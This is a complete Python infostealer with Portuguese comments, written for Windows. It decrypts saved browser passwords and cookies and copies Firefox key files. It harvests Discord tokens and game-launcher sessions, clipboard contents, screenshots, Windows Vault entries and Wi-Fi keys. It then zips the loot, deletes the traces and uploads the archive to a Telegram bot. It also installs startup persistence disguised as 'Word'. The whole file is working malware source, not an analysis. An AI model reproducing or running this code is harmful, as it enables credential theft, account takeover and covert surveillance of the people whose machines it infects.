import os
import json
import base64
import shutil
import sqlite3
import win32crypt
import subprocess
import socket
import uuid
import platform
import time
import getpass
import tempfile
import psutil
import zipfile
import requests
import sys
from datetime import datetime
from pathlib import Path
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.backends import default_backend

try:
    from PIL import ImageGrab, Image
except ImportError:
    ImageGrab = None
    Image = None

# --- LOG ---
def log(msg, path):
    with open(path / "log.txt", 'a', encoding='utf-8') as f:
        f.write(f"[{datetime.now()}] {msg}\n")

# --- PASTAS ---
def criar_pasta_saida():
    base = Path.home() / "Documents" / "Fax" / "Drafts"
    base.mkdir(parents=True, exist_ok=True)
    recentes = base / "arquivos recentes"
    recentes.mkdir(exist_ok=True)
    return base, recentes

def create_temp_dir():
    return Path(tempfile.mkdtemp())

# --- MÉTODOS DE DECODIFICAÇÃO DE SENHAS CHROMIUM (3 métodos) ---
def decrypt_password_aes_gcm(enc_password, master_key):
    try:
        if enc_password.startswith(b'v10') or enc_password.startswith(b'v11'):
            enc_password = enc_password[3:]
            iv, cipher_text, tag = enc_password[:12], enc_password[12:-16], enc_password[-16:]
            cipher = Cipher(algorithms.AES(master_key), modes.GCM(iv, tag), backend=default_backend())
            decryptor = cipher.decryptor()
            decrypted = decryptor.update(cipher_text) + decryptor.finalize()
            return decrypted.decode()
    except Exception:
        pass
    return None

def decrypt_password_dpapi(enc_password):
    try:
        return win32crypt.CryptUnprotectData(enc_password, None, None, None, 0)[1].decode()
    except Exception:
        return None

def decrypt_password_base64(enc_password):
    try:
        decoded = base64.b64decode(enc_password)
        return decoded.decode(errors='ignore')
    except Exception:
        return None

def decrypt_password_multi(enc_password, master_key):
    res = decrypt_password_aes_gcm(enc_password, master_key)
    if res:
        return res
    res = decrypt_password_dpapi(enc_password)
    if res:
        return res
    res = decrypt_password_base64(enc_password)
    if res:
        return res
    return "<Senha criptografada não recuperada>"

# --- EXTRAÇÃO DE DADOS CHROMIUM GENERIC (senhas, histórico, cookies, autofill) ---
def get_passwords_chromium_generic(output_path, temp_dir, browser_name, base_path):
    try:
        if not os.path.exists(base_path):
            return
        local_state_path = os.path.join(base_path, 'Local State')
        if not os.path.exists(local_state_path):
            return

        with open(local_state_path, 'r', encoding='utf-8') as f:
            encrypted_key = base64.b64decode(json.load(f)['os_crypt']['encrypted_key'])[5:]
        master_key = win32crypt.CryptUnprotectData(encrypted_key, None, None, None, 0)[1]

        profiles = [d for d in os.listdir(base_path) if d.startswith('Profile') or d == 'Default']
        with open(output_path / f"senhas_{browser_name}.txt", 'w', encoding='utf-8') as f:
            for profile in profiles:
                login_db = os.path.join(base_path, profile, 'Login Data')
                if not os.path.exists(login_db):
                    continue
                temp_login = temp_dir / f'Login_{browser_name}_{profile}.db'
                shutil.copyfile(login_db, temp_login)
                conn = sqlite3.connect(temp_login)
                cursor = conn.cursor()
                cursor.execute('SELECT origin_url, username_value, password_value FROM logins')
                for url, user, enc_pass in cursor.fetchall():
                    if user or enc_pass:
                        dec_pass = decrypt_password_multi(enc_pass, master_key)
                        f.write(f"URL: {url}\nUsuário: {user}\nSenha: {dec_pass}\n\n")
                conn.close()
    except Exception as e:
        log(f"[{browser_name}] Erro ao coletar senhas: {e}", output_path)

def get_history_chromium_generic(output_path, temp_dir, browser_name, base_path):
    try:
        profiles = [d for d in os.listdir(base_path) if d.startswith('Profile') or d == 'Default']
        with open(output_path / f"historico_{browser_name}.txt", 'w', encoding='utf-8') as f:
            for profile in profiles:
                history_file = os.path.join(base_path, profile, 'History')
                if not os.path.exists(history_file):
                    continue
                temp_hist = temp_dir / f'History_{browser_name}_{profile}.db'
                shutil.copyfile(history_file, temp_hist)
                conn = sqlite3.connect(temp_hist)
                cursor = conn.cursor()
                cursor.execute("SELECT url, title FROM urls ORDER BY last_visit_time DESC LIMIT 20")
                for url, title in cursor.fetchall():
                    f.write(f"{title} - {url}\n")
                conn.close()
    except Exception as e:
        log(f"[{browser_name}] Erro ao coletar histórico: {e}", output_path)

def get_cookies_chromium_generic(output_path, temp_dir, browser_name, base_path):
    try:
        local_state_path = os.path.join(base_path, 'Local State')
        if not os.path.exists(local_state_path):
            return
        with open(local_state_path, 'r', encoding='utf-8') as f:
            encrypted_key = base64.b64decode(json.load(f)['os_crypt']['encrypted_key'])[5:]
        master_key = win32crypt.CryptUnprotectData(encrypted_key, None, None, None, 0)[1]

        profiles = [d for d in os.listdir(base_path) if d.startswith('Profile') or d == 'Default']
        with open(output_path / f"cookies_{browser_name}.txt", 'w', encoding='utf-8') as f:
            for profile in profiles:
                cookies_db = os.path.join(base_path, profile, 'Cookies')
                if not os.path.exists(cookies_db):
                    continue
                temp_cookies = temp_dir / f'Cookies_{browser_name}_{profile}.db'
                shutil.copyfile(cookies_db, temp_cookies)
                conn = sqlite3.connect(temp_cookies)
                cursor = conn.cursor()
                cursor.execute("SELECT host_key, name, encrypted_value FROM cookies")
                for host, name, enc_val in cursor.fetchall():
                    dec = decrypt_password_multi(enc_val, master_key)
                    f.write(f"{host} - {name} = {dec}\n")
                conn.close()
    except Exception as e:
        log(f"[{browser_name}] Erro ao coletar cookies: {e}", output_path)

def get_autofill_chromium_generic(output_path, temp_dir, browser_name, base_path):
    try:
        profiles = [d for d in os.listdir(base_path) if d.startswith('Profile') or d == 'Default']
        with open(output_path / f"autofill_{browser_name}.txt", 'w', encoding='utf-8') as f:
            for profile in profiles:
                autofill_db = os.path.join(base_path, profile, 'Web Data')
                if not os.path.exists(autofill_db):
                    continue
                temp_copy = temp_dir / f"WebData_{browser_name}_{profile}.db"
                shutil.copyfile(autofill_db, temp_copy)
                conn = sqlite3.connect(temp_copy)
                cursor = conn.cursor()
                cursor.execute("SELECT name, value FROM autofill")
                for name, value in cursor.fetchall():
                    f.write(f"{name}: {value}\n")
                conn.close()
    except Exception as e:
        log(f"[{browser_name}] Erro ao coletar autofill: {e}", output_path)

# --- FIREFOX: 3 MÉTODOS PARA SENHAS ---
def get_firefox_passwords(output_path):
    try:
        ff_path = Path(os.environ['APPDATA']) / 'Mozilla' / 'Firefox' / 'Profiles'
        for profile in ff_path.glob("*.default*"):
            for file in ['logins.json', 'key4.db']:
                src = profile / file
                if src.exists():
                    shutil.copy2(src, output_path / f"firefox_{file}")
    except Exception as e:
        log(f"Erro ao coletar dados do Firefox: {e}", output_path)

    # Método 2: Copiar arquivos sensíveis para análise offline
    try:
        for profile in ff_path.glob("*.default*"):
            for file in ['logins.json', 'key4.db', 'cert9.db', 'key3.db']:
                src = profile / file
                if src.exists():
                    shutil.copy2(src, output_path / f"firefox_{file}")
    except Exception as e:
        log(f"Firefox método 2 erro: {e}", output_path)

    # Método 3: Aviso para análise manual
    log("Firefox: utilize ferramenta externa para decodificação das senhas a partir dos arquivos copiados.", output_path)

# --- NOVAS FUNÇÕES PARA TOKENS E DADOS DE APLICATIVOS DE JOGOS E MENSAGENS ---

def get_discord_tokens(output_path):
    try:
        roaming = Path(os.environ['APPDATA'])
        local = Path(os.environ['LOCALAPPDATA'])
        paths = [
            roaming / "Discord",
            roaming / "DiscordCanary",
            roaming / "DiscordPTB",
            local / "Google" / "Chrome" / "User Data" / "Default",
            local / "BraveSoftware" / "Brave-Browser" / "User Data" / "Default",
            local / "Microsoft" / "Edge" / "User Data" / "Default",
        ]

        token_patterns = [
            r"[\w-]{24}\.[\w-]{6}\.[\w-]{27}",  # classic token
            r"mfa\.[\w-]{84}"  # MFA token
        ]

        import re
        tokens_found = set()

        for path in paths:
            leveldb = path / "Local Storage" / "leveldb"
            if not leveldb.exists():
                continue
            for file in leveldb.glob("*.ldb"):
                try:
                    content = file.read_text(errors='ignore')
                    for pattern in token_patterns:
                        for match in re.findall(pattern, content):
                            tokens_found.add(match)
                except Exception:
                    pass

        with open(output_path / "discord_tokens.txt", 'w', encoding='utf-8') as f:
            for token in tokens_found:
                f.write(token + "\n")
    except Exception as e:
        log(f"Erro ao coletar tokens do Discord: {e}", output_path)

def get_steam_tokens(output_path):
    try:
        steam_path = Path(os.environ['PROGRAMFILES(X86)']) / "Steam" / "config"
        if not steam_path.exists():
            return
        tokens = []

        # Método 1: loginusers.vdf
        loginusers = steam_path / "loginusers.vdf"
        if loginusers.exists():
            tokens.append(f"loginusers.vdf:\n{loginusers.read_text(errors='ignore')}\n")

        # Método 2: ssfn files
        ssfn_files = list(steam_path.parent.glob("ssfn*"))
        for ssfn in ssfn_files:
            tokens.append(f"{ssfn.name} (arquivo binário) - tamanho: {ssfn.stat().st_size} bytes\n")

        # Método 3: localconfig.vdf
        localconfig = steam_path / "localconfig.vdf"
        if localconfig.exists():
            tokens.append(f"localconfig.vdf:\n{localconfig.read_text(errors='ignore')}\n")

        with open(output_path / "steam_tokens.txt", 'w', encoding='utf-8') as f:
            for item in tokens:
                f.write(item + "\n")
    except Exception as e:
        log(f"Erro ao coletar tokens do Steam: {e}", output_path)

def get_epicgames_tokens(output_path):
    try:
        epic_path = Path(os.environ['LOCALAPPDATA']) / "EpicGamesLauncher" / "Saved" / "WebCache" / "Cache"
        tokens = []

        # Método 1: arquivos .ldb do WebCache
        if epic_path.exists():
            for file in epic_path.glob("*.ldb"):
                try:
                    content = file.read_text(errors='ignore')
                    tokens.append(f"Conteúdo {file.name}:\n{content}\n")
                except Exception:
                    pass

        # Método 2: arquivos logs
        logs_path = Path(os.environ['LOCALAPPDATA']) / "EpicGamesLauncher" / "Saved" / "Logs"
        if logs_path.exists():
            for log_file in logs_path.glob("*.log"):
                try:
                    content = log_file.read_text(errors='ignore')
                    tokens.append(f"Log {log_file.name}:\n{content}\n")
                except Exception:
                    pass

        # Método 3: ini config files
        ini_path = Path(os.environ['LOCALAPPDATA']) / "EpicGamesLauncher" / "Saved" / "Config"
        if ini_path.exists():
            for ini_file in ini_path.rglob("*.ini"):
                try:
                    content = ini_file.read_text(errors='ignore')
                    tokens.append(f"Config {ini_file.name}:\n{content}\n")
                except Exception:
                    pass

        with open(output_path / "epicgames_tokens.txt", 'w', encoding='utf-8') as f:
            for item in tokens:
                f.write(item + "\n")
    except Exception as e:
        log(f"Erro ao coletar tokens do Epic Games: {e}", output_path)

def get_gog_galaxy_tokens(output_path):
    try:
        gog_path = Path(os.environ['LOCALAPPDATA']) / "GOG.com" / "Galaxy" / "storage"
        tokens = []

        # Método 1: galaxy.db (SQLite)
        db_path = gog_path / "galaxy.db"
        if db_path.exists():
            temp_db = output_path / "galaxy_temp.db"
            shutil.copyfile(db_path, temp_db)
            try:
                conn = sqlite3.connect(temp_db)
                cursor = conn.cursor()
                cursor.execute("SELECT * FROM local_storage")
                rows = cursor.fetchall()
                tokens.append("galaxy.db local_storage:\n")
                for row in rows:
                    tokens.append(str(row))
                conn.close()
            except Exception:
                pass
            temp_db.unlink(missing_ok=True)

        # Método 2: galaxy-communication.db (SQLite)
        db_path2 = gog_path / "galaxy-communication.db"
        if db_path2.exists():
            temp_db2 = output_path / "galaxy_communication_temp.db"
            shutil.copyfile(db_path2, temp_db2)
            try:
                conn2 = sqlite3.connect(temp_db2)
                cursor2 = conn2.cursor()
                cursor2.execute("SELECT * FROM messages")
                rows2 = cursor2.fetchall()
                tokens.append("galaxy-communication.db messages:\n")
                for row in rows2:
                    tokens.append(str(row))
                conn2.close()
            except Exception:
                pass
            temp_db2.unlink(missing_ok=True)

        # Método 3: arquivos JSON de configuração
        config_path = gog_path / "config"
        if config_path.exists():
            for json_file in config_path.glob("*.json"):
                try:
                    content = json_file.read_text(errors='ignore')
                    tokens.append(f"Config JSON {json_file.name}:\n{content}\n")
                except Exception:
                    pass

        with open(output_path / "gog_galaxy_tokens.txt", 'w', encoding='utf-8') as f:
            for item in tokens:
                f.write(item + "\n")
    except Exception as e:
        log(f"Erro ao coletar tokens do GOG Galaxy: {e}", output_path)

def get_ubisoft_tokens(output_path):
    try:
        ubisoft_path = Path(os.environ['LOCALAPPDATA']) / "Ubisoft" / "Ubisoft Game Launcher"
        tokens = []

        # Método 1: arquivos launcher.log
        log_path = ubisoft_path / "logs" / "launcher.log"
        if log_path.exists():
            tokens.append(log_path.read_text(errors='ignore'))

        # Método 2: arquivos JSON na pasta cache
        cache_path = ubisoft_path / "cache"
        if cache_path.exists():
            for json_file in cache_path.glob("*.json"):
                try:
                    tokens.append(json_file.read_text(errors='ignore'))
                except Exception:
                    pass

        # Método 3: registro do Windows (exemplo para chave de registro do token)
        try:
            import winreg
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Ubisoft\Launcher")
            value, _ = winreg.QueryValueEx(key, "UserToken")
            tokens.append(f"UserToken registry: {value}")
            winreg.CloseKey(key)
        except Exception:
            tokens.append("Não conseguiu ler UserToken no registro")

        with open(output_path / "ubisoft_tokens.txt", 'w', encoding='utf-8') as f:
            for item in tokens:
                f.write(item + "\n")
    except Exception as e:
        log(f"Erro ao coletar tokens do Ubisoft: {e}", output_path)

def get_rockstar_tokens(output_path):
    try:
        rockstar_path = Path(os.environ['LOCALAPPDATA']) / "Rockstar Games"
        tokens = []

        # Método 1: profiles.dat
        profiles_dat = rockstar_path / "profiles.dat"
        if profiles_dat.exists():
            tokens.append(profiles_dat.read_text(errors='ignore'))

        # Método 2: logs
        logs_path = rockstar_path / "logs"
        if logs_path.exists():
            for log_file in logs_path.glob("*.log"):
                try:
                    tokens.append(log_file.read_text(errors='ignore'))
                except Exception:
                    pass

        # Método 3: arquivos XML de configuração
        config_path = rockstar_path / "profiles"
        if config_path.exists():
            for xml_file in config_path.glob("*.xml"):
                try:
                    tokens.append(xml_file.read_text(errors='ignore'))
                except Exception:
                    pass

        with open(output_path / "rockstar_tokens.txt", 'w', encoding='utf-8') as f:
            for item in tokens:
                f.write(item + "\n")
    except Exception as e:
        log(f"Erro ao coletar tokens do Rockstar: {e}", output_path)

def get_ea_origin_tokens(output_path):
    try:
        ea_path = Path(os.environ['PROGRAMDATA']) / "Origin" / "LocalContent"
        tokens = []

        # Método 1: arquivos .cookie e .session
        for file in ea_path.glob("*.*"):
            if file.suffix in ['.cookie', '.session']:
                tokens.append(f"{file.name}:\n{file.read_text(errors='ignore')}\n")

        # Método 2: arquivos no AppData
        ea_appdata = Path(os.environ['APPDATA']) / "Origin"
        if ea_appdata.exists():
            for file in ea_appdata.glob("*.*"):
                if file.suffix in ['.cookie', '.session', '.log']:
                    try:
                        tokens.append(f"{file.name}:\n{file.read_text(errors='ignore')}\n")
                    except Exception:
                        pass

        # Método 3: arquivos de log no ProgramData
        logs_path = Path(os.environ['PROGRAMDATA']) / "Origin" / "Logs"
        if logs_path.exists():
            for log_file in logs_path.glob("*.log"):
                try:
                    tokens.append(log_file.read_text(errors='ignore'))
                except Exception:
                    pass

        with open(output_path / "ea_origin_tokens.txt", 'w', encoding='utf-8') as f:
            for item in tokens:
                f.write(item + "\n")
    except Exception as e:
        log(f"Erro ao coletar tokens do EA Origin: {e}", output_path)

# --- DEMAIS COLETAS (clipboard, processos, sistema, wifi, screenshot, usuários, antivírus, etc) ---
def get_clipboard_extendido(output_path):
    try:
        import win32clipboard
        win32clipboard.OpenClipboard()
        try:
            data = win32clipboard.GetClipboardData()
            with open(output_path / "clipboard.txt", 'w', encoding='utf-8') as f:
                f.write(data)
        except Exception:
            pass
        try:
            if Image is None:
                raise ImportError("PIL não instalado")
            if win32clipboard.IsClipboardFormatAvailable(win32clipboard.CF_DIB):
                import io
                data = win32clipboard.GetClipboardData(win32clipboard.CF_DIB)
                bmp = Image.open(io.BytesIO(data))
                bmp.save(output_path / "clipboard_image.png")
        except Exception as e:
            log(f"Erro ao salvar imagem do clipboard: {e}", output_path)
        win32clipboard.CloseClipboard()
    except Exception as e:
        log(f"Erro ao acessar clipboard estendido: {e}", output_path)

def list_processes(output_path):
    try:
        with open(output_path / "processos.txt", 'w', encoding='utf-8') as f:
            for proc in psutil.process_iter(['pid', 'name']):
                f.write(f"{proc.info['pid']} - {proc.info['name']}\n")
    except Exception as e:
        log(f"Erro ao listar processos: {e}", output_path)

def get_system_info(output_path):
    try:
        user = getpass.getuser()
        host = platform.node()
        os_version = platform.platform()
        uptime = time.time() - psutil.boot_time()
        ip = socket.gethostbyname(socket.gethostname())
        mac = ':'.join(format(s, '02x') for s in uuid.getnode().to_bytes(6, 'big'))
        with open(output_path / "sistema.txt", 'w', encoding='utf-8') as f:
            f.write(
                f"Usuário: {user}\nHost: {host}\nWindows: {os_version}\nUptime: {uptime / 3600:.2f} horas\nIP: {ip}\nMAC: {mac}\n")
    except Exception as e:
        log(f"Erro ao coletar info do sistema: {e}", output_path)

def get_windows_vault(output_path):
    try:
        result = subprocess.check_output("cmdkey /list", shell=True).decode(errors="ignore")
        with open(output_path / "credenciais.txt", 'w', encoding='utf-8') as f:
            f.write(result)
    except Exception as e:
        log(f"Erro ao coletar credenciais do Windows Vault: {e}", output_path)

def get_wifi_profiles(output_path):
    try:
        profiles_data = subprocess.check_output("netsh wlan show profiles", shell=True).decode(errors='ignore')
        profiles = []
        for line in profiles_data.split('\n'):
            if "All User Profile" in line:
                profiles.append(line.split(":")[1].strip())
        with open(output_path / "wifi_senhas.txt", "w", encoding="utf-8") as f:
            for profile in profiles:
                try:
                    results = subprocess.check_output(f'netsh wlan show profile name="{profile}" key=clear',
                                                      shell=True).decode(errors='ignore')
                    f.write(f"Perfil: {profile}\n")
                    for l in results.split('\n'):
                        if "Key Content" in l:
                            f.write(f"{l.strip()}\n")
                    f.write("\n")
                except Exception as e:
                    f.write(f"Não foi possível obter a senha do perfil: {profile} - {e}\n\n")
    except Exception as e:
        log(f"Erro ao coletar Wi-Fi: {e}", output_path)

def screenshot(pasta_arquivos_recentes):
    if ImageGrab is None:
        log("PIL não instalado, não foi possível capturar screenshot", pasta_arquivos_recentes)
        return
    try:
        img = ImageGrab.grab()
        img_path = pasta_arquivos_recentes / "screenshot.png"
        img.save(img_path)
    except Exception as e:
        log(f"Erro ao capturar screenshot: {e}", pasta_arquivos_recentes)

def get_windows_users_and_groups(output_path):
    try:
        users = subprocess.check_output('net user', shell=True).decode(errors='ignore')
        groups = subprocess.check_output('net localgroup', shell=True).decode(errors='ignore')
        with open(output_path / "usuarios.txt", 'w', encoding='utf-8') as f:
            f.write("=== Usuários Locais ===\n")
            f.write(users)
            f.write("\n\n=== Grupos Locais ===\n")
            f.write(groups)
    except Exception as e:
        log(f"Erro ao coletar usuários e grupos: {e}", output_path)

def get_antivirus_firewall_status(output_path):
    try:
        av = subprocess.check_output(
            'wmic /namespace:\\\\root\\SecurityCenter2 path AntiVirusProduct get displayName /format:list',
            shell=True).decode(errors='ignore')
        fw = subprocess.check_output('netsh advfirewall show allprofiles', shell=True).decode(errors='ignore')
        with open(output_path / "antivirus_firewall.txt", 'w', encoding='utf-8') as f:
            f.write("=== Antivírus Instalados ===\n")
            f.write(av.strip())
            f.write("\n\n=== Status do Firewall ===\n")
            f.write(fw.strip())
    except Exception as e:
        log(f"Erro ao coletar antivírus/firewall: {e}", output_path)

# --- ZIPAR E REMOVER TXT/PNG ---
def zipar_txts_e_imagens_remover(origem, pasta_arquivos_recentes, destino_zip):
    arquivos_zip = (
            list(origem.glob("*.txt")) +
            list(origem.glob("firefox_*.db")) +  # inclui cert9.db, key4.db, etc
            list(pasta_arquivos_recentes.glob("*.txt")) +
            list(pasta_arquivos_recentes.glob("*.png"))
    )
    if not arquivos_zip:
        return
    with zipfile.ZipFile(destino_zip, 'w', compression=zipfile.ZIP_DEFLATED) as zf:
        for f in arquivos_zip:
            zf.write(f, arcname=f.name)
    # Apaga os arquivos zipados
    for f in arquivos_zip:
        try:
            f.unlink()
        except Exception as e:
            print(f"Erro ao deletar {f}: {e}")

# --- ENVIAR ZIP VIA TELEGRAM ---
def enviar_zip_para_telegram(caminho_zip):
    token = "841"
    chat_id = "845"
    url = f"https://api.telegram.org/bot{token}/sendDocument"

    if not os.path.exists(caminho_zip):
        print(f"❌ Arquivo zip não encontrado: {caminho_zip}")
        return

    with open(caminho_zip, "rb") as f:
        files = {"document": f}
        data = {"chat_id": chat_id}
        response = requests.post(url, data=data, files=files)

    if response.status_code == 200:
        print(f"[✔] ZIP enviado com sucesso: {caminho_zip}")
    else:
        print(f"[❌] Falha ao enviar ZIP. Código: {response.status_code} - {response.text}")

# --- MOVER SCRIPT PARA DRAFTS ---
def mover_para_drafts_apos_execucao():
    destino = Path.home() / "Documents" / "Fax" / "Drafts"
    destino.mkdir(parents=True, exist_ok=True)

    atual = Path(sys.argv[0]).resolve()
    destino_final = destino / atual.name

    if atual != destino_final:
        try:
            shutil.copy2(atual, destino_final)
            print(f"[✔] Script copiado para: {destino_final}")
        except Exception as e:
            print(f"[❌] Falha ao copiar o script: {e}")

# --- PERSISTÊNCIA COM BAT NA PASTA DE STARTUP ---
def criar_bat_inicializar():
    caminho_word = Path.home() / "Documents" / "Fax" / "Drafts" / "Word.exe"
    pasta_startup = Path(os.environ['APPDATA']) / "Microsoft" / "Windows" / "Start Menu" / "Programs" / "Startup"
    pasta_startup.mkdir(parents=True, exist_ok=True)
    conteudo_bat = f'start "" "{caminho_word}"\n'
    bat_path = pasta_startup / "Word.bat"
    with open(bat_path, 'w', encoding='utf-8') as f:
        f.write(conteudo_bat)
    print(f"Arquivo .bat criado e copiado para a pasta Startup: {bat_path}")

# --- PRINCIPAL ---
def main():
    out, pasta_arquivos_recentes = criar_pasta_saida()
    temp = create_temp_dir()

    # Definições caminhos browsers Chromium (múltiplos navegadores)
    chromium_browsers = {
        "chrome": os.path.join(os.environ.get('LOCALAPPDATA', ''), "Google", "Chrome", "User Data"),
        "edge": os.path.join(os.environ.get('LOCALAPPDATA', ''), "Microsoft", "Edge", "User Data"),
        "brave": os.path.join(os.environ.get('LOCALAPPDATA', ''), "BraveSoftware", "Brave-Browser", "User Data"),
        "opera": os.path.join(os.environ.get('APPDATA', ''), "Opera Software", "Opera Stable"),
    }

    # Extrair dados Chromium múltiplos browsers
    for browser_name, base_path in chromium_browsers.items():
        get_passwords_chromium_generic(out, temp, browser_name, base_path)
        get_history_chromium_generic(out, temp, browser_name, base_path)
        get_cookies_chromium_generic(out, temp, browser_name, base_path)
        get_autofill_chromium_generic(out, temp, browser_name, base_path)

    # Firefox
    get_firefox_passwords(out)

    # Novas funções: coletar tokens/apps
    get_discord_tokens(out)
    get_steam_tokens(out)
    get_epicgames_tokens(out)
    get_gog_galaxy_tokens(out)
    get_ubisoft_tokens(out)
    get_rockstar_tokens(out)
    get_ea_origin_tokens(out)

    # Demais coletas
    get_clipboard_extendido(out)
    list_processes(out)
    get_system_info(out)
    get_windows_vault(out)
    get_wifi_profiles(out)
    screenshot(pasta_arquivos_recentes)
    get_windows_users_and_groups(out)
    get_antivirus_firewall_status(out)

    shutil.rmtree(temp, ignore_errors=True)

    destino_zip = out / "Tools.zip"
    zipar_txts_e_imagens_remover(out, pasta_arquivos_recentes, destino_zip)

    enviar_zip_para_telegram(str(destino_zip))

    mover_para_drafts_apos_execucao()
    criar_bat_inicializar()

if __name__ == "__main__":
    main()
